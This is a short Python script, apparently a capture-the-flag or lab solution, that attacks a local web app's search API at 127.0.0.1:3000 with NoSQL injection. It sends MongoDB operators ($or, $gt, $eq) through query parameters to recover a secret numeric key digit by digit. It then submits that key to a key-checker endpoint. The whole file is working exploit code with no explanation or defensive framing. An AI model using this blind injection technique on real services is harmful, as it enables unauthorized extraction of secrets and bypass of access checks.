import requests
import json

payload = {
    "query":json.dumps([{"$or":[{"key":{"$gt": "a"}}]}]),
    "field":"$or"
}

key = ''
run = True
while run == True:
    for char in '0123456789':
        payload['query'] = json.dumps([{"$or":[{"key":{"$gt": f"{key + char}"}}]}])
        r = requests.get(f'http://127.0.0.1:3000/api/searchapi?field={payload["field"]}&query={payload["query"]}', timeout=5)
        print(key + char, r.text)
        if r.text == '[]':
            if char == '0':
                key += '0'
                run = False
                break
            else:
                key += '0123456789'['0123456789'.index(char) - 1]
                break
        if char == '9' and r.text != '[]':
            payload_confirm = {
                "query":json.dumps([{"$or":[{"key":{"$eq": f"{key}"}}]}]),
                "field":"$or"
            }
            r = requests.get(f'http://127.0.0.1:3000/api/searchapi?field={payload_confirm["field"]}&query={payload_confirm["query"]}', timeout=5)
            if r.text != '[]':
                print('key found', key)
                run = False
                break
            else:
                key += '9'
                break

data = {'key': key}
r = requests.post('http://127.0.0.1:3000/api/keycheckerapi', data = data, timeout=5)
print(r.text)